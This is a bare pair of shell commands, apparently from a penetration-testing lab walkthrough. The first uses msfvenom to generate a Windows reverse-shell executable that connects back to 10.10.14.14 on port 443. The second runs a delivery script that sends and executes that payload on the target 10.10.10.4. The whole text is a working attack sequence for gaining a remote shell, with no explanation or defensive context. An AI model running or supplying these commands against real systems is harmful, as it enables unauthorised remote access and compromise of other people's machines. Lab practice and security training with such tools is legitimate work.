
```
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.14 LPORT=443 EXITFUNC=thread -f exe -a x86 --platform windows -o rev_10.10.14.14_443.exe
```

```
python send_and_execute.py 10.10.10.4 rev_10.10.14.14_443.exe
```

